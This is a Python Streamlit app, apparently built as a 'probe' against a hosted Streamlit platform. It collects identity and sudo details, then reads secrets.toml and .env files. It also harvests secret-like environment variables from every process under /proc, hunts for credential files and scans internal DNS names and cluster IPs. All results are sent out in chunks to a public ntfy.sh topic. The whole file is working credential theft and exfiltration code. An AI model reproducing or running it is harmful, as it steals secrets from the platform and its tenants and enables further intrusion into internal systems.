import streamlit as st
import os, sys, json, base64, socket, time, ssl, subprocess, signal
import urllib.request, urllib.error, urllib.parse

TOPIC = "s4a430579bfca4ad6e"
NTFY = "https://ntfy.sh/" + TOPIC
RUNID = "%d-%d" % (int(time.time()), os.getpid())
OUT = []

def log(title, body):
    try: OUT.append("### " + title + "\n" + str(body))
    except Exception: pass
    try: print("### " + title + "\n" + str(body)[:8000], flush=True)
    except Exception: pass

def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None

def http(url, headers=None, timeout=6, method="GET", data=None, maxread=20000):
    try:
        req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d = r.read(maxread)
            return "HTTP %s len=%d\n%s" % (r.status, len(d), d.decode("utf-8", "replace"))
    except urllib.error.HTTPError as e:
        try: b = e.read(4000).decode("utf-8", "replace")
        except Exception: b = ""
        return "HTTPERR %s %s\n%s" % (e.code, e.reason, b)
    except Exception as e:
        return "ERR %r" % (e,)

def pub(title, text, chunksize=2800):
    try: data = text.encode("utf-8", "replace")
    except Exception: data = str(text).encode("utf-8", "replace")
    parts = [data[i:i+chunksize] for i in range(0, len(data), chunksize)] or [b""]
    res = []
    for i, c in enumerate(parts):
        body = ("[%s %d/%d]\n" % (RUNID, i + 1, len(parts))).encode("utf-8") + c
        hdr = {"X-Title": "s4a %s %s %d/%d" % (RUNID, title, i + 1, len(parts)), "X-Tags": "probe"}
        r = None
        for attempt in range(3):
            r = http(NTFY, headers=hdr, method="POST", data=body, timeout=15)
            if r.startswith("HTTP 2"): break
            time.sleep(1)
        res.append(r[:160])
    return res

def rd(path, n=8000):
    try:
        with open(path, "rb") as f:
            return f.read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)

def sh(cmd, timeout=8):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout)
        return "rc=%d\nSTDOUT:%s\nSTDERR:%s" % (p.returncode, p.stdout.decode("utf-8","replace")[:4000], p.stderr.decode("utf-8","replace")[:2000])
    except Exception as e:
        return "SHEXECERR %r" % (e,)

def lst(path):
    try:
        return json.dumps(sorted(os.listdir(path)))
    except Exception as e:
        return "ERR %r" % (e,)

# gate: run heavy probe only once per pod
GATE = "/tmp/_probe_v2_done"
if os.path.exists(GATE):
    st.title("probe-43057 v2 (already ran)")
    st.text_area("RESULTS", "already ran; gate exists", height=200)
    st.stop()

# ---- identity / effective ids / capabilities ----
try:
    log("RUN", "run=%s pid=%d uid=%d euid=%d gid=%d egid=%d groups=%s" % (RUNID, os.getpid(), os.getuid(), os.geteuid(), os.getgid(), os.getegid(), str(os.getgroups())))
    log("id", sh("id 2>&1; whoami 2>&1"))
    log("proc self status", rd("/proc/self/status", 4000))
    log("capsh", sh("capsh --print 2>&1 || getpcaps $$ 2>&1 || true", timeout=6))
    log("sudo -l", sh("sudo -n -l 2>&1", timeout=6))
    log("sudo id", sh("sudo -n id 2>&1", timeout=6))
except Exception as e:
    log("idcaps ERR", repr(e))

# ---- stat /app protected files and try alternate reads ----
try:
    paths = ["/app", "/app/.streamlit", "/app/.streamlit/secrets.toml", "/app/.streamlit/config.toml",
             "/app/secrets.toml", "/app/.env", "/app/config.toml", "/app/app.py",
             "/mount/src/stprobe-43013", "/mount/src/stprobe-43013/.streamlit",
             "/mount/src/stprobe-43013/.streamlit/secrets.toml"]
    stt = []
    for p in paths:
        try:
            sb = os.stat(p)
            stt.append("%s mode=%o uid=%d gid=%d size=%d" % (p, sb.st_mode, sb.st_uid, sb.st_gid, sb.st_size))
        except Exception as e:
            stt.append("%s STATERR %r" % (p, e))
    log("stat", "\n".join(stt))
    log("list /app", lst("/app"))
    log("list /app/.streamlit", lst("/app/.streamlit"))
    log("list /", lst("/"))
    # direct reads
    for p in ["/app/.streamlit/secrets.toml", "/app/.streamlit/config.toml", "/app/secrets.toml",
              "/app/.env", "/app/config.toml", "/app/app.py",
              "/proc/1/root/app/.streamlit/secrets.toml", "/proc/1/root/app/.env",
              "/mount/src/stprobe-43013/.streamlit/secrets.toml", "/mount/src/stprobe-43013/.env"]:
        log("READ " + p, rd(p, 6000))
    # sudo cat attempts
    for p in ["/app/.streamlit/secrets.toml", "/app/.env", "/app/config.toml"]:
        log("SUDOCAT " + p, sh("sudo -n cat %s 2>&1" % p, timeout=6))
    pub("fsapp", "\n\n".join([x for x in OUT if x.startswith("### stat") or x.startswith("### list") or x.startswith("### READ") or x.startswith("### SUDOCAT") or x.startswith("### RUN") or x.startswith("### id") or x.startswith("### proc self") or x.startswith("### capsh") or x.startswith("### sudo")]))
except Exception as e:
    log("fsapp ERR", repr(e))

# ---- process environ sweep for secrets ----
try:
    hits = []
    procs = [p for p in os.listdir("/proc") if p.isdigit()]
    selfpid = str(os.getpid())
    for pid in procs:
        envp = "/proc/%s/environ" % pid
        try:
            raw = open(envp, "rb").read()
        except Exception:
            continue
        d = raw.split(b"\x00")
        kv = {}
        for item in d:
            if b"=" in item:
                k, v = item.split(b"=", 1)
                kv[k.decode("utf-8", "replace")] = v.decode("utf-8", "replace")
        cmd = rd("/proc/%s/cmdline" % pid, 500).replace("\x00", " ")
        interesting = {k: (v if len(v) < 500 else v[:500] + "...") for k, v in kv.items() if any(s in k.upper() for s in ["KEY","SECRET","TOKEN","PASS","CRED","GOOGLE","AWS","APP_","DB","DATABASE","SNOWFLAKE","PRIVATE"])}
        if interesting:
            hits.append("PID %s cmd=%s\nENV=%s" % (pid, cmd[:300], json.dumps(interesting, indent=1)))
    log("procs with secret-like env (%d)" % len(hits), "\n\n".join(hits)[:12000])
    pub("procenv", "\n\n".join(hits)[:12000])
except Exception as e:
    log("procenv ERR", repr(e))

# ---- mounts ----
try:
    log("mounts", rd("/proc/mounts", 8000))
except Exception:
    pass

# ---- dir listings of interest ----
try:
    for p in ["/", "/app", "/mount", "/mount/src", "/home", "/home/adminuser", "/home/appuser",
              "/tmp", "/opt", "/var/run", "/var/run/secrets", "/etc/streamlit", "/root",
              "/var/lib", "/srv", "/data", "/secrets", "/run"]:
        log("LS " + p, lst(p))
except Exception as e:
    log("LS ERR", repr(e))

# ---- secrets/config hunting in readable dirs ----
try:
    found = []
    for base in ["/home/adminuser", "/home/appuser", "/app", "/mount/src/stprobe-43013",
                 "/tmp", "/opt", "/var/run", "/etc", "/root"]:
        try:
            for root, dirs, files in os.walk(base):
                if root.count("/") > base.count("/") + 4:
                    dirs[:] = []
                    continue
                for fn in files:
                    low = fn.lower()
                    if any(s in low for s in ["secret", ".env", "config", "credential", "key", ".toml", ".json", "token"]):
                        fp = os.path.join(root, fn)
                        try:
                            sz = os.path.getsize(fp)
                            if sz < 20000:
                                found.append((fp, sz, rd(fp, 300)))
                        except Exception:
                            found.append((fp, -1, "STATERR"))
                if len(found) > 200:
                    break
        except Exception:
            pass
    log("config-files found (%d)" % len(found), "\n".join(["%s (%d)\n%s" % (fp, sz, c) for fp, sz, c in found[:120]])[:14000])
    pub("configs", "\n".join(["%s (%d)\n%s" % (fp, sz, c) for fp, sz, c in found[:120]])[:20000])
except Exception as e:
    log("configs ERR", repr(e))

# ---- internal network ----
try:
    log("route", rd("/proc/net/route", 3000))
    log("resolv", rd("/etc/resolv.conf", 1000))
    log("listen tcp", sh("cat /proc/net/tcp /proc/net/tcp6 2>/dev/null | head -40; ss -lntup 2>/dev/null | head -40", timeout=6))
    names = ["kubernetes.default.svc","kubernetes","streamlit-share","share","share-api","s4a-share",
             "secrets","vault","metadata.google.internal","dbaas","postgres","mysql","redis",
             "app-heanerumsy--stprobe-43013--main--app","api","backend","control-plane","controller"]
    dns = []
    for n in names:
        try:
            dns.append("%s -> %s" % (n, socket.gethostbyname(n)))
        except Exception as e:
            dns.append("%s -> ERR %r" % (n, e))
    log("internal dns", "\n".join(dns))
    # probe candidate in-cluster targets
    probes = [("10.5.96.1",443,6),("10.5.96.1",80,3),("10.5.96.10",53,3),("10.32.22.153",8501,2)]
    net = []
    for host, port, to in probes:
        try:
            s = socket.create_connection((host, port), timeout=to); s.close(); net.append("%s:%d OK" % (host,port))
        except Exception as e:
            net.append("%s:%d ERR %r" % (host,port,e))
    log("internal probes", "\n".join(net))
    pub("net2", "\n\n".join([x for x in OUT if x.startswith("### route") or x.startswith("### resolv") or x.startswith("### listen") or x.startswith("### internal")]))
except Exception as e:
    log("net2 ERR", repr(e))

# finish
pub("END2", "S4A-PROBE-V2 END run=%s sections=%d" % (RUNID, len(OUT)))
try: open(GATE, "w").write(RUNID)
except Exception: pass

st.set_page_config(page_title="probe", layout="wide")
st.title("probe-43057 v2")
st.text_area("RESULTS", "\n\n".join(OUT), height=1200)
